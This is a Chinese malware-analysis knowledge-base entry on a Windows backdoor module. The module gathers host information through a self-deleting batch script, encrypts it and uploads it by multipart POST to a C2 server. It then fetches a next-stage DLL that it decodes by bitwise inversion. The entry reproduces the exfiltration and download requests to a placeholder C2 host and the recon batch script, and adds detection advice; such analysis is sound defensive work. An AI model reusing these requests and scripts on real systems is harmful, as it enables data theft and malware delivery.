---
id: code-analysis-reverse-windows-bat-recon-encrypted-multipart-c2-downloader
title: 后门借批处理收集主机信息并加密 multipart 回传，GET 下载下一阶段经按位取反写入 zyx.dll
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: bat-host-recon-encrypted-multipart-c2-downloader
tags:
- windows
- malware
- recon
- batch-script
- wininet
- multipart
- http-c2
- downloader
- appdata
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1183
  verified_at: '2026-12-13T19:41:11+08:00'
  notes: 已核对图片 44-52：%APPDATA%\Microsoft\Network 与 xyz、a_%04x.bat 内容与自删、Sleep/PathFileExists 轮询、sub_401FA0 加密、固定 WebKit boundary、MAX_FILE_SIZE/userfile/flower02+计算机名、Mozilla/5.0 GET download.php、按位取反写 zyx.dll 均与原文和截图一致；已把 PoC boundary 改为原文固定常量。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-bat-recon-encrypted-multipart-c2-downloader/
draft: false
kb_aliases:
- 批处理信息收集
- multipart 加密回传
- HTTP 下载器
- WinExec 执行 bat
- '%APPDATA%\Microsoft\Network 伪装'
- 按位取反解密 DLL
---

## 一句话结论

常驻后门（已伪装为 `userinit.exe` 的进程）先在 `%APPDATA%\Microsoft\Network` 创建伪装目录与 `xyz` 文件，再在临时目录写一个随机命名的 `.bat`，内容是用 `dir` 枚举 Recent/Program Files、`systeminfo`、`tasklist`、`tasklist /M` 并把输出全部重定向到 `xyz`（末尾自删）；随后 `WinExec` 执行该批处理并轮询等待删除完成，读取 `xyz` 用自定义函数加密，按 `multipart/form-data`（字段 `MAX_FILE_SIZE` 与 `userfile`，文件名 `flower02`+计算机名）POST 到 C2 的 `post.php`；再用 `GET download.php?filename=flower02` 下载下一阶段，对响应逐字节按位取反后写入同目录 `zyx.dll` 供后续加载。

## 原理

- **伪装目录**：`%APPDATA%\Microsoft\Network` 与 Windows 自带目录层级相似，存放采集结果 `xyz` 与后续 DLL `zyx.dll`，降低人工排查注意。
- **批处理收集**：把多条信息收集命令写入一次性的 `.bat`，由 `WinExec` 一次启动执行，避免样本反复创建进程；所有输出重定向（`>>`）到同一个 `xyz`，最后 `del` 删除自身批处理减少痕迹。
- **随机命名**：用 `GetTickCount` 作为 `srand` 种子，`rand()` 生成 `a_%04x.bat` 形式的随机文件名；执行后用 `PathFileExists`/`Sleep` 轮询批处理是否已自删，以此同步采集完成。
- **外传编码**：读取 `xyz` 原始内容后调用样本自带加密函数（原文未展开算法），再拼成固定 boundary 的 multipart 表单；请求头 Host 为固定 C2 域名，`InternetOpen` 的 User-Agent 使用 `Mozilla/5.0` 伪装浏览器。
- **下载与解密**：同一 C2 上 `GET download.php?filename=flower02` 取下一阶段；响应数据逐字节做按位取反（`~b`，等价 XOR 0xFF）后 `CreateFile`/`WriteFile` 落成 `zyx.dll`。
- **边界**：原文未取得下载到的文件，`zyx.dll` 的最终功能未知；采集用的命令、表单结构、按位取反解密均已从样本中还原。

## 触发条件

- 后门已在受害者用户会话中运行（本链为其后续模块）。
- 可写 `%APPDATA%` 与 `%TEMP%`，可执行 `cmd.exe`/批处理（`WinExec`）。
- 可出网访问固定 C2（HTTP 80），且 C2 的 `post.php`/`download.php` 在线。

## 利用步骤

1. `SHGetSpecialFolderPathA(CSIDL_APPDATA)` 拼接 `Microsoft\Network`，`CreateDirectoryA`，构造 `xyz` 路径。
2. `SHGetSpecialFolderPathA(CSIDL_RECENT/CSIDL_PROGRAM_FILES)` 取短路径，`sprintf` 生成 `dir /s ... >> xyz`、`systeminfo >> xyz`、`tasklist >> xyz`、`tasklist /M >> xyz`、`del <bat>` 等命令写入临时 `.bat`。
3. `WinExec(<bat>, 0)`，随后循环 `Sleep`+`PathFileExists` 等待批处理自删。
4. 读取 `xyz`，调用加密函数，拼 multipart 表单，`InternetOpen`/`InternetConnect`/`HttpOpenRequest`/`HttpSendRequest` POST 到 `post.php`。
5. `HttpOpenRequest(..., "GET", "download.php?filename=flower02", ...)` 并读取响应；逐字节按位取反后写入 `%APPDATA%\Microsoft\Network\zyx.dll`。

## PoC

无完整 PoC（样本行为分析）。已还原的请求与落盘形态：

```text
POST /home/jpg/post.php HTTP/1.0
Host: <c2-domain>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarywphFxMBe19cSjFnG   # 固定常量，非随机生成

--boundary
Content-Disposition: form-data; name="MAX_FILE_SIZE"

10000000
--boundary
Content-Disposition: form-data; name="userfile"; filename="flower02<ComputerName>"
Content-Type: application/octet-stream

<加密后的 xyz 内容>
--boundary--
```

```text
GET /home/jpg/download.php?filename=flower02 HTTP/1.0
Host: <c2-domain>

# 响应逐字节: out[i] = ~resp[i]
# CreateFile("%APPDATA%\Microsoft\Network\zyx.dll") + WriteFile
```

```bat
@echo off
dir /s <Recent 短路径> >> %APPDATA%\MICROS~1\Network\xyz
dir /s <Program Files 短路径> >> %APPDATA%\MICROS~1\Network\xyz
systeminfo >> %APPDATA%\MICROS~1\Network\xyz
tasklist >> %APPDATA%\MICROS~1\Network\xyz
tasklist /M >> %APPDATA%\MICROS~1\Network\xyz
del <本批处理完整路径>
```

## 变体与关联

- 变体：信息收集可换成 PowerShell/WMI；回传可换 JSON/base64；下载解密可换 XOR/RC4 等。
- 关联：[[code-analysis-reverse-anti-debug-registry-systemproductname-virtual-vm-check]]——同一后门在执行本链前先做反 VM 门禁。
- 关联：[[code-analysis-reverse-windows-memory-pe-userinit-process-replacement]]——本后门代码即运行在被替换的 `userinit.exe` 进程中。
- 关联：[[pentest-c2-kimsuky-powershell-backdoor-rc4-c2-protocol-reimplementation]]（同一组织另一套 C2 协议实现，可对照下载器设计）。

## 检测与防御

- 检测：`%APPDATA%\Microsoft\Network` 下出现 `xyz`/`zyx.dll`；`%TEMP%` 出现随机名 `a_%04x.bat` 且内容为 `dir/systeminfo/tasklist` 重定向；`WinExec` 执行批处理后自删。
- 检测：进程（尤其 `userinit.exe`）发起 multipart POST 到固定域名 `post.php`、随后 GET `download.php?filename=...`；`User-Agent: Mozilla/5.0` 但进程非浏览器。
- 防御：出网白名单/代理审计；EDR 监控批处理写读与自删；限制办公终端到未知 HTTP C2 的访问；升级上游组件并降权运行。
